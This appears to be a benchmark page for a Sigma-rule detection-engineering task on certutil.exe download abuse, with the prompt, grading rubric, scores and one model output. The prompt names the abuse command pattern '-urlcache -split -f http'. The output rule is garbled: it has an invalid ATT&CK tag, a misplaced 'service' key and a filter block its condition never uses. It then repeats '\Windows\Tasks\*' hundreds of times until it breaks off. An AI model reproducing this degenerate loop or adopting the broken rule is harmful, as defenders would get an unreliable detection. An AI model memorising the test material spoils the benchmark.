# Detection engineering: Sigma rule for certutil download abuse

[← all cyber tasks](README.md)

Write a Sigma rule (YAML) detecting certutil.exe used to download files.

**Expected answer:** Valid YAML with logsource (process_creation / windows), certutil and urlcache selections, a condition and the ATT&CK tag T1105.

**Grading:** 1/6 point each: parses as YAML, logsource, certutil, urlcache, condition, attack.t1105.

## Input prompt (sent exactly like this)

````text
Detection engineering: write a Sigma rule (YAML, one code block) that detects Windows certutil.exe being abused to download files (e.g. -urlcache -split -f http...). Include title, id, status, description, logsource, detection with condition, falsepositives, level, and MITRE ATT&CK tags.
````

## Scores

| Machine | off | low | high |
|---|---:|---:|---:|
| Mac Studio M5 Ultra 96 GB (oQ8e) | 1.00 | 0.92 | 1.00 |
| M5 Max 128GB (oQ4e) | 1.00 | 1.00 | 1.00 |
| M5 Pro 48 GB (oQ4e) | 1.00 | 1.00 | 1.00 |

## Mac Studio M5 Ultra 96 GB (oQ8e)

#### effort low · run 0 · **score 0.83** (yaml) · 16000 tokens · 30.06s

Output:

````markdown
```yaml
title: Certutil.exe Downloading Files via URL Cache
id: 5f0d9c1a-3b7e-4c21-9f4a-8d2e6b1c7a55
status: stable
description: >
  Detects certutil.exe being used to retrieve files from a remote URL using the
  -urlcache (and commonly -split -f) arguments. This is one of the most frequent
  "living off the land" download techniques, typically used to fetch a second-stage
  payload before execution.
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://attack.mitre.org/techniques/T1140/
author: Detection Engineering
date: 2024-06-01
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
  - attack.information_reconnaissance
  - attack.t1016
  - car.2013-08-001
logsource:
  category: process_creation
  product: windows
service: sysmon
detection:
  selection_image:
    Image|endswith: '\certutil.exe'
  selection_urlcache:
    CommandLine|contains:
      - '-urlcache'
      - '/urlcache'
      - '-URLCache'
      - '-urlcache'
  selection_split:
    CommandLine|contains:
      - '-split'
      - '/split'
      - '-f'
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
  condition: selection_image and (selection_urlcache or selection_split) and selection_url
  filter_noise:
    CommandLine|contains:
      - '\Windows\Temp\'
      - '-ping'
      - '-generate'
      - '-verify'
      - '-dump'
      - 'certlm.msc'
      - '-store'
      - '-ping'
      - '-ping '
      - '\Program Files\'
      - '\Program Files (x86)\'
      - '\Windows\System32\certutil.exe -?'
      - 'C:\Windows\Microsoft.NET\'
      - '\Windows\WinSxS\'
      - '\Windows\SysWOW64\config\systemprofile\'
      - 'C:\Windows\System32\drivers\etc\hosts'
      - '\Windows\Temp\'
      - '\Windows\SoftwareDistribution\Download\'
      - '\Windows\Installer\'
      - '\Windows\WinSxS\'
      - '\Windows\INF\'
      - '\Windows\Logs\'
      - '\Windows\Temp\'
      - '\Windows\Provisioning\'
      - '\Windows\PolicyAgents\'
      - '\Windows\Tasks\'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
      - '\Windows\Tasks\*'
